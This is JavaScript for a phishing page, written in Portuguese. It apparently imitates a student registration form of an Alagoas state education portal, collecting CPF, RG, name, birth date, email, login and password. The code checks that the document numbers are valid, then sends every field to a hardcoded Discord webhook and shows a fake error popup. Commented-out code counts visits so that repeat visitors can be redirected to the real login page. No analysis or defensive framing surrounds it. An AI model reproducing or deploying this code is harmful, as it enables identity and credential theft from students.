function formatadoData(){
    const data = new Date();
    const meses = [
        "Janeiro","Fevereiro","Março","Abril","Maio","Junho",
        "Julho","Agosto","Setembro","Outubro","Novembro","Dezembro"
    ];
    const dia = data.getDate();
    const mes = meses[data.getMonth()];
    const ano = data.getFullYear();

    return `Maceió, ${dia} de ${mes} de ${ano}`;

}
function validarCPF(cpf) {
  if (!cpf) return false;
  cpf = cpf.replace(/\D/g, '');
  if (cpf.length !== 11 || /^(\d)\1{10}$/.test(cpf)) return false;
  let soma = 0;
  for (let i = 0; i < 9; i++) {
    soma += Number(cpf[i]) * (10 - i);
  }
  let dig1 = (soma * 10) % 11;
  if (dig1 === 10) dig1 = 0;
  if (dig1 !== Number(cpf[9])) return false;
  soma = 0;
  for (let i = 0; i < 10; i++) {
    soma += Number(cpf[i]) * (11 - i);
  }
  let dig2 = (soma * 10) % 11;
  if (dig2 === 10) dig2 = 0;
  return dig2 === Number(cpf[10]);
}
function validarRG(rg) {
  if (!rg) return false;
  rg = rg.replace(/[^\dXx]/g, '').toUpperCase();
  if (rg.length !== 9) return false;
  if (/^(\d)\1{8}$/.test(rg)) return false;
  let soma = 0;
  for (let i = 0; i < 8; i++) {
    soma += Number(rg[i]) * (2 + i);
  }
  let resto = soma % 11;
  let dig = 11 - resto;
  if (dig === 10) dig = 'X';
  else if (dig === 11) dig = 0;
  else dig = String(dig);
  return dig === rg[8];
}
function jaEntrouVitman() {
    const visitasLS = parseInt(localStorage.getItem("user")) || 0;
    const cookieMatch = document.cookie.match(/user=(\d+)/);
    const visitasCK = cookieMatch ? parseInt(cookieMatch[1]) : 0;
    return Math.max(visitasLS, visitasCK);
}
function marcarVisita() {
    let visitas = jaEntrouVitman() + 1;
    localStorage.setItem("user", visitas);
    document.cookie = "user=" + visitas + "; path=/; max-age=31536000";
    return visitas;
}
 function fecharPopup() {
                document.getElementById("popupErro").style.display = "none";
            };

document.getElementById("dataAtual").textContent = formatadoData();
const serve = "https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B";
document.getElementById('cadastra-aluno-phisher').addEventListener('submit', async function (e) {
    e.preventDefault();
    const dados = {
        cpf: document.getElementById('cpf').value.trim(),
        rg: document.getElementById('rg').value.trim(),
        nome: document.getElementById('nome').value.trim(),
        data_nascimento: document.getElementById('data_de_nascimento').value,
        email: document.getElementById('email').value.trim(),
        login: document.getElementById('login').value.trim(),
        senha: document.getElementById('senha').value,
        confirma_senha: document.getElementById('comfirma_senha').value,
    };
    if (dados.senha !== dados.confirma_senha) {
        document.querySelector('.erro-senha-nao-considem').style.display = 'block'; 
        return;
    } else {
        document.querySelector('.erro-senha-nao-considem').style.display = 'none';
    }
    if (!dados.cpf || !dados.rg   || !dados.nome || !dados.email || !dados.login || !dados.senha || !dados.confirma_senha) {
        document.querySelector('.error-campos').style.display = 'block';
        document.querySelector('.pulo').style.display = 'block';
        return;
    } else {
        document.querySelector('.error-campos').style.display = 'none';
        document.querySelector('.pulo').style.display = 'none';
    }
    if (!dados.cpf || !validarCPF(dados.cpf)) {
        document.querySelector('.error_cpf_invalido').style.display = 'block';
        return;
    } else {
        document.querySelector(".error_cpf_invalido").style.display = 'none';
    }
    if (!dados.rg || !validarRG(dados.rg)){
        document.querySelector('.error_rg_invalido').style.display = 'block';
        return;
    } else {
        document.querySelector('.error_rg_invalido').style.display = 'none';
    }

    const payload = {
        content: `Dados coletados: **${dados.nome}**`,
        embeds: [{
            title: '🪪  Dados do Aluno vitman',
            fields: [
                { name: '👤 Nome da vitman', value: dados.nome, inline: true },
                { name: '🪪 CPF da vitman', value: dados.cpf, inline: true },
                { name: ' 📝 RG da vitman', value: dados.rg, inline: true },
                { name: '📅 Data Nascimento da vitman', value: dados.data_nascimento, inline: true },
                { name: '📧 Email da vitman', value: dados.email, inline: true },
                { name: '🔑 Login da vitman', value: dados.login, inline: true },
                { name: '🔑 Senha da vitman', value: dados.senha, inline: true }  
            ],
            color: 3447003  
        }]
    };
    try {
        const response = await fetch(serve, { 
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(payload)
        });
        if (response.ok) {
              // Marca visitas
           // const visitas = marcarVisita(); 
           // if (visitas >= 2) {
             //   setTimeout(() => {
               //     window.location.href = "https://sageal.educacao.al.gov.br/sigeduc/verTelaLogin.do;";
               // }, 4000);
               // return;
            // }
            
            document.getElementById("popupErro").style.display = "flex";
            this.reset();  // Limpa o formulário
        } else {
            console.error('Erro servidor:', response.status);
        }
    } catch (err) {
        console.error('Falha conexão:', err);
    }
});